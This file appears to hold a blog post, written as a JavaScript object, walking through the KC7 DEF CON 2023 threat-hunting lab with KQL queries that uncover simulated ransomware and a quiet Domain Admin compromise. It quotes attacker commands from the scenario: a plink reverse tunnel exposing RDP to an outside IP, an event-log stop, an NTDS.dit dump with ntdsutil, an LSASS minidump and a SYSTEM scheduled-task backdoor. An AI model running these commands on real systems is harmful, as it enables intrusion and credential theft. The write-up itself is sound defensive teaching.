/**
 * Post: DefCon 2023 Write-Up: MCJ Walker, An Impossible Identity Crisis
 */
window.PL1_POSTS.push({
  slug: "defcon2023-writeup-impossible-identity-crisis",
  title: "DefCon 2023 Write-Up: An Impossible Identity Crisis",
  subtitle: "Unwinding two overlapping intrusions at once: why loud BitLocker ransomware across 164 hosts was only half the story, and how behavioral KQL hunting uncovered a quiet Domain Admin compromise underneath.",
  date: "2026-12-15",
  readTime: "16 min read",
  category: ["THREAT HUNTING", "WRITE-UP"],
  mitre: ["T1566.002", "T1110.003", "T1003.001", "T1003.003", "T1053.005", "T1486"],
  summary: "Walking through the investigation methodology behind KC7's DEF CON 2023 challenge: expanding phishing infrastructure via PassiveDNS, then filtering out noisy WMI logs to catch silent LSASS and NTDS.dit theft.",
  sections: [
    {
      id: "two-adversaries-trap",
      heading: "01. The Incident Response Trap: Two Adversaries at Once",
      blocks: [
        {
          type: "p",
          text: "KC7's DEF CON 2023 scenario (**Madam C.J. Walker Manufacturing Company**, `mcjwalker.com`, `1,867` employees inside the `CJWalker` database) models a classic SOC headache: **two unrelated intrusions happening in the same week**. One crew detonates BitLocker ransomware across more than a hundred machines. The other crew quietly sprays passwords, steals Domain Admin credentials, and exfiltrates R&D files."
        },
        {
          type: "p",
          text: "In a real incident, the loud ransomware eats 100% of the team's oxygen. The point of this walkthrough isn't just listing answers, it is showing how to unwind the ransomware methodically first, then step back and hunt for signals that don't belong to the ransomware crew."
        }
      ]
    },
    {
      id: "unwinding-bitlocker",
      heading: "02. Unwinding the BitLocker Wave Back to Patient Zero",
      blocks: [
        {
          type: "p",
          text: "When 164 machines suddenly show a BitLocker recovery screen saying `Your drives are Encrypted! Contact us immediately: killmonger@onionmail.org`, you already have your first search string. Querying `ProcessEvents` for `RecoveryKeyMessage` (or the registry path `HKLM\\SOFTWARE\\Policies\\Microsoft\\FVE`) lets you scope the blast radius (`164` unique hosts between `2323-07-31T12:26:52Z` and `2323-07-31T15:56:33Z`) and immediately find patient zero by sorting ascending."
        },
        {
          type: "p",
          text: "The earliest host hit was **`XOGC-DESKTOP`**, owned by Warehouse Supervisor **Dan Haley** (`dahaley`, `10.10.2.24`). Now the question shifts: *how long were they on `XOGC-DESKTOP` before detonation?* Pulling all `ProcessEvents` and `FileCreationEvents` on `XOGC-DESKTOP` across the prior week reveals the entire pre-ransomware staging timeline."
        },
        {
          type: "code",
          language: "kql",
          title: "01_patient_zero_timeline.kql",
          code: `// 1. Scope the ransomware wave and isolate the earliest affected host
ProcessEvents
| where process_commandline has "RecoveryKeyMessage"
| summarize hosts = dcount(hostname), first = min(timestamp), last = max(timestamp)

// 2. Rewind the timeline on patient zero (XOGC-DESKTOP) to see pre-detonation prep
ProcessEvents
| where hostname == "XOGC-DESKTOP"
| project timestamp, parent_process_name, process_name, process_commandline
| order by timestamp asc`
        },
        {
          type: "p",
          text: "Reading `XOGC-DESKTOP` from top to bottom tells a clear story. On `2323-07-31`, right around detonation, the actor killed logging (`net stop eventlog /y`) and enabled the BitLocker feature (`ADD-WindowsFeature BitLocker -Restart`). Five days earlier, on `2323-07-26`, they staged persistence and remote access: creating `C:\\ProgramData\\Microsoft\\Windows\\DllHost\\`, dropping a masqueraded `dllhost.exe` (`e3eac25c...7cd2`, which VirusTotal / Fortinet flags as **`Riskware/Frp`**, Fast Reverse Proxy), and running `plink.exe` (`-R 0.0.0.0:1251:127.0.0.1:3389 102.17.151.174 -P 22 -l forward -pw Socks@123`) to expose RDP over an SSH tunnel."
        },
        {
          type: "p",
          text: "Looking in `FileCreationEvents` on `XOGC-DESKTOP` just seconds before `dllhost.exe` appeared (`2323-07-26 12:10:15Z`) shows Dan Haley's browser downloading **`Renewable_Energy_Investment.docx`** (`31beba23...8ec7`). Checking `OutboundNetworkEvents` for `10.10.2.24` gives the exact download URL (`https://renewableenergy.com/public/share/published/Renewable_Energy_Investment.docx`), which hands us our pivot into `Email`."
        }
      ]
    },
    {
      id: "scoping-phishing-infra",
      heading: "03. Scoping the Phishing Infrastructure (Iterative Pivoting)",
      blocks: [
        {
          type: "p",
          text: "Finding one lure email (`2323-07-26T11:47:24Z`, sender `org_competition@yandex.com`, subject `[EXTERNAL] FW: Critical: Energy Supply Chain Disruption Alert.`, sent to `17` people) is only the tip of the iceberg. If you stop after blocking `org_competition@yandex.com`, you miss the rest of the campaign."
        },
        {
          type: "p",
          text: "The trick is **iterative pivoting** across different indicator types. First, check the email headers: `reply_to` is `org@yandex.com`, which jumps our victim scope from `17` employees to `115`. Next, extract every domain from the links inside those `org@yandex.com` emails (`parse_url(link).Host`), and search `Email` for *any* sender using those `9` domains (`134` employees across `9` subjects). Finally, take the least-used domain (`energy-power.net`), look up its IPs in `PassiveDns` (`205.189.134.79` and `220.179.84.178`), and pull all **12** co-hosted sibling domains."
        },
        {
          type: "code",
          language: "kql",
          title: "02_iterative_phishing_expansion.kql",
          code: `// Step A: Pivot from reply_to -> unique link domains -> all emails using those domains
let doms = Email
| where sender == "org@yandex.com" or reply_to == "org@yandex.com"
| extend host = tostring(parse_url(link).Host)
| where isnotempty(host)
| distinct host;
Email
| extend host = tostring(parse_url(link).Host)
| where host in (doms)
| summarize recipients = dcount(recipient), subjects = dcount(subject)

// Step B: Pivot via PassiveDns on the rarest domain to catch sibling infrastructure
let ips = PassiveDns | where domain == "energy-power.net" | distinct ip;
PassiveDns
| where ip in (ips)
| summarize sibling_domains = dcount(domain), domains = make_set(domain)`
        },
        {
          type: "p",
          text: "Combining all senders, `reply_to` addresses, co-hosted domains, and `.docx` attachment names reveals the true size of the BitLocker crew's campaign: **336** total phishing emails across 5 sender/reply-to accounts, **305** allowed past the mail gateway (`241` CLEAN + `64` SUSPICIOUS), and **305** file downloads across `301` hosts."
        }
      ]
    },
    {
      id: "hunting-ghost-in-the-wire",
      heading: "04. Hunting the Quiet Intrusion (Filtering Out Noise)",
      blocks: [
        {
          type: "p",
          text: "Now step back: what if there is another actor in the network who never dropped a ransom note? To find a quiet intrusion, you hunt **attacker behaviors** rather than ransomware IOCs. One reliable place to start is encoded PowerShell (`-enc`) in `ProcessEvents`."
        },
        {
          type: "p",
          text: "When you query `ProcessEvents | where process_commandline has \"-enc\"`, you immediately hit a wall of legitimate admin telemetry (`Invoke-WmiMethod -ComputerName ...`, Base64 starting with `SW52b2tlLVdtaU1ldGhvZC`). That is normal in real environments: **exclude the known benign pattern** instead of abandoning the query. Once you filter that WMI noise out, two glaring commands jump off the screen across **4** R&D Directors' workstations (`IYIP-DESKTOP`, `JP0X-DESKTOP`, `JIRM-MACHINE`, `9A2B-MACHINE`)."
        },
        {
          type: "code",
          language: "kql",
          title: "03_hunt_encoded_powershell_and_schtasks.kql",
          code: `// Filter out repetitive benign WMI noise to expose stealthy encoded PowerShell
ProcessEvents
| where process_commandline has "-enc"
| where not(process_commandline has "SW52b2tlLVdtaU1ldGhvZCAtQ29tcHV0ZXJOYW1l")
| summarize hits = count(), hosts = make_set(hostname) by process_commandline

// Hunt unusual scheduled tasks across the fleet (not tied to DllHost/BitLocker)
ProcessEvents
| where process_name =~ "schtasks.exe"
| summarize hits = count(), hosts = dcount(hostname) by process_commandline`
        },
        {
          type: "p",
          text: "Decoding those PowerShell blobs exposes the silent espionage mission on `2323-07-30`: first, `Get-ChildItem ... Copy-Item` swept every `.docx`, `.ppt`, `.pdf`, and `.xlsx` into `C:\\ScooterEnergyResearch`; second, `Compress-Archive` packed them into **`ScooterEnergyResearch.zip`**; third, a double-obfuscated `[ChaR[]]` array built a `Send-MailMessage` command with subject **`Game Set Match`** to mail the zip out. Alongside that, the scheduled-task hunt surfaces an hourly SYSTEM backdoor (`schtasks /create /sc hourly /tn \"IsThisYourKing\" /tr \"C:\\\\Windows\\\\Temp\\\\ggwp.exe\" /ru SYSTEM`)."
        }
      ]
    },
    {
      id: "dc-dump-lsass-and-spray",
      heading: "05. Connecting the Dots: DC Dump, LSASS Theft, and Password Spray",
      blocks: [
        {
          type: "p",
          text: "Once you find `ScooterEnergyResearch.zip` on four separate R&D Directors' machines, ask yourself: *how did the actor gain access to all four directors?* That usually points to a Domain Controller compromise. Checking `ProcessEvents` on `DOMAIN_CONTROLLER_01` confirms it immediately: at **`2323-07-30T15:29:43Z`**, **`teberry_domain_admin`** ran `ntdsutil \"ac i ntds \"ifm\" \"create full C:\\Windows\\Temp\\Ntds_dit\" q q` to dump Active Directory credentials."
        },
        {
          type: "p",
          text: "Here is a subtle trap when tracing credential theft: **where an account logged in from is not always where its password was stolen.** Checking `AuthenticationEvents` on `DOMAIN_CONTROLLER_01` shows `teberry_domain_admin` logged in via RDP from `10.10.3.98` (`9Z3U-DESKTOP`, owned by **`biharrell`**). Yet there was no LSASS dump on `9Z3U-DESKTOP`. To find where `teberry_domain_admin` was *harvested*, you join `Minidump` events against historical `domain_admin` logins. That points to **`XCMX-MACHINE`** (`jodrahota`): Teresa Berry had RDP'd onto that sales workstation back on `2323-06-11`, and the attackers dumped LSASS (`comsvc.dll, Minidump 552 C:\\Windows\\Temp\\host.dmp full`) there on `2323-07-26`."
        },
        {
          type: "code",
          language: "kql",
          title: "04_trace_da_theft_and_initial_spray.kql",
          code: `// 1. Find where teberry_domain_admin logged in FROM (pivot workstation)
AuthenticationEvents
| where hostname == "DOMAIN_CONTROLLER_01" and username == "teberry_domain_admin"
| join kind=inner (Employees | project ip_addr, username, name, hostname) on $left.src_ip == $right.ip_addr

// 2. Find where teberry_domain_admin was STOLEN (correlate LSASS dumps with prior DA sessions)
let dumps = ProcessEvents | where process_commandline has "Minidump" | project dump_ts = timestamp, hostname, victim_user = username;
AuthenticationEvents
| where username has "domain_admin"
| join kind=inner dumps on hostname
| project login_ts = timestamp, dump_ts, hostname, victim_user, username

// 3. Trace biharrell's initial compromise back to the Password Spray User-Agent
AuthenticationEvents
| where user_agent == "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.14; rv:69.0) Gecko/20100101 Firefox/69.0"
| summarize targeted = dcount(username), compromised = dcountif(username, result == "Successful Login")`
        },
        {
          type: "p",
          text: "Finally, checking `AuthenticationEvents` for how the attacker first got onto `biharrell`'s account takes us to **`2323-06-22T11:33:58Z`** on `MAIL-SERVER01` (`src_ip = 176.191.116.208`). Looking at that login's `user_agent` (`Mozilla/5.0 (Macintosh; Intel Mac OS X 10.14; rv:69.0) Gecko/20100101 Firefox/69.0`) uncovers a month-long distributed **`Password Spray`** targeting **718** accounts and compromising **46** of them."
        },
        {
          type: "table",
          headers: ["Intrusion Track", "Initial Access", "Key Pivot / Tooling", "Final Impact"],
          rows: [
            ["Track 1: BitLocker Crew", "336 phishing emails (`org@yandex.com` + 12 co-hosted domains, 305 downloads)", "`Renewable_Energy_Investment.docx` -> `dllhost.exe` (`Riskware/Frp`) + `plink.exe` (`102.17.151.174`)", "`net stop eventlog /y` + `RecoveryKeyMessage` (`killmonger@onionmail.org`) across 164 hosts"],
            ["Track 2: Stealth Espionage", "Distributed `Password Spray` on `MAIL-SERVER01` (718 targeted, 46 compromised)", "`jodrahota` LSASS dump -> `teberry_domain_admin` -> `biharrell` pivot to `DOMAIN_CONTROLLER_01` (`ntdsutil`)", "`IsThisYourKing` (`ggwp.exe`) persistence + `ScooterEnergyResearch.zip` exfil (`Game Set Match`) from 4 R&D Directors"]
          ]
        },
        {
          type: "callout",
          variant: "tip",
          label: "KEY TAKEAWAYS",
          text: "First, never let Domain Admins RDP onto standard user workstations (`XCMX-MACHINE`), or credential residue in LSASS will turn one compromised sales laptop into a domain-wide breach weeks later. Second, MFA on external mail stops low-and-slow password sprays cold. Third, always test behavioral hypotheses (encoded PowerShell, unusual scheduled tasks) even when an obvious ransomware incident is already keeping you busy."
        }
      ]
    }
  ]
});
